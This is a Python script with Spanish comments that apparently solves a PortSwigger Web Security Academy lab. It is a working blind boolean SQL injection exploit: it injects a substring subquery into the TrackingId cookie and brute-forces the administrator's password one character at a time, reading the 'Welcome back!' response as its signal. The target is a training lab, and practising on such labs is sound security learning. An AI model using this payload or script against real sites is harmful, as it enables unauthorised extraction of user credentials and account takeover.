#!/usr/bin/python3

from pwn import log
import requests
import signal
import sys
import string
import time

# Función para manejar Ctrl+C
def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

main_url = "https://0a2d00e504635f92862b115d00ae006d.web-security-academy.net"
characters = string.ascii_lowercase + string.digits

def makeRequest():
    password = ""

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando ataque")
    time.sleep(2)

    p2 = log.progress("Password")

    for position in range(1, 21):
        for character in characters:
            cookies = {
                'TrackingId': "yrd7OkbLLld9F6Va' and (select substring(password,%d,1) from users where username = 'administrator')='%s" % (position, character),
                'session': 'z3DtV9Puh44gRBOfNWjSi9g5CMEjBbzZ'
            }
            p1.status(f"Probando posición {position}, carácter '{character}'")

            try:
                r = requests.get(main_url, cookies=cookies)
                if "Welcome back!" in r.text:
                    password += character
                    p2.status(password)
                    break
            except requests.exceptions.RequestException as e:
                p1.failure(f"Error en la conexión: {e}")
                return

if __name__ == '__main__':
    makeRequest()

